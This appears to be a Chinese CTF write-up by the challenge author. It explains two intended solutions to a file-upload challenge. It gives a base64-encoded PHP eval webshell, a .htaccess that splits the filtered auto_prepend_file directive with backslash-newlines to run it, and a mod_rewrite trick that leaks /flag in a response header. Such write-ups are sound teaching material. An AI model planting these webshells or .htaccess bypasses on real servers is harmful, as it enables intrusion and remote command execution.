文件内容直接过滤`<`，防止直接上传一句话木马。同时还过滤了php_value auto_prepend_file和auto_append_file

## 预期解1
首先就是利用.htaccess的文件包含功能，因为没有过滤php，所以是可以利用php伪协议。我们只要上传一个111.txt，里面是base64编码后的一句话木马
```
PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7Pz4=
```
解码后是
```
<?php @eval($_POST['cmd']);?>
```
再上传一个.htaccess文件来进行包含
```
AddType application/x-httpd-php .txt
php_val\
ue auto_pre\
pend_fi\
le "php://filter/convert.base64-decode/resource=111.txt"
```
可以使用\加换行绕过。
这样就相当于包含了111.txt就可以命令执行了
![](photo/Pasted%20image%2020260811120542.png)
## 预期解2
因为我在配置文件了开启了headers和rewrite模块，所以是可以利用重写引擎来做的。
直接上传一个.htaccess
```
RewriteEngine On
RewriteCond expr "file('/flag') =~ /(.+)/"
RewriteRule .* - [E=FLAG_CONTENT:%1]
Header set X-Test-Expr "%{FLAG_CONTENT}e"
```
再随意上传一个合法文件，去访问这个文件，在文件的响应头里就可以看到flag
![](photo/Pasted%20image%2020260811121248.png)
这样一步到位，不用绕黑名单了。
这个payload意思就是
- 第一行`RewriteEngine On`开启URL重写引擎。
- `RewriteCond`定义一个重写条件，只有满足这个条件，紧接着的 `RewriteRule` 才会被执行。
- `expr`表达式进行判断和正则捕获/flag文件。
- `RewriteRule .* - [E=FLAG_CONTENT:%1]`设置一个环境变量来保存/flag文件内容
- `Header set X-Test-Expr "%{FLAG_CONTENT}e"`将环境变量写到响应头里。












